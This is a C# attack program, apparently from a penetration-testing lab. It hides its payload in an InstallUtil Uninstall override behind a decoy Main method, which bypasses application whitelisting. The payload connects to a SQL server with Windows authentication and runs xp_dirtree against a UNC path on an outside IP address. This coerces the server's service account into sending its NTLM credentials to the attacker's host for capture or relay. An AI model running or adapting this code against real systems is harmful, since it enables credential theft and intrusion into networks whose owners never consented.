using System;
using System.Management.Automation;
using System.Management.Automation.Runspaces;
using System.Configuration.Install;
using System.Data.SqlClient;

namespace InstallUtil_custom_exe
{
    internal class Program
    {
        static void Main(string[] args)
        {
            Console.WriteLine("This is the main method which is a decoy");
        }
    }

    [System.ComponentModel.RunInstaller(true)]
    public class Sample : System.Configuration.Install.Installer
    {
        //Put DLLImports here

        //End of DLLImports

        public override void Uninstall(System.Collections.IDictionary savedState)
        {
            //Put custom code here
            String sqlServer = "sql05.tricky.com";
            String database = "master";

            // Windows Authentication Login
            String conString = "Server = " + sqlServer + "; Database = " + database + "; Integrated Security = True;";

            SqlConnection con = new SqlConnection(conString);

            try
            {
                con.Open();
                Console.WriteLine("Auth success!");
            }
            catch
            {
                Console.WriteLine("Auth failed");
                Environment.Exit(0);
            }

            String query = "EXEC master..xp_dirtree \"\\\\192.168.45.214\\\\test\";";
            SqlCommand command = new SqlCommand(query, con);
            SqlDataReader reader = command.ExecuteReader();
            reader.Close();


            con.Close();
            //End of custom code
        }
    }
}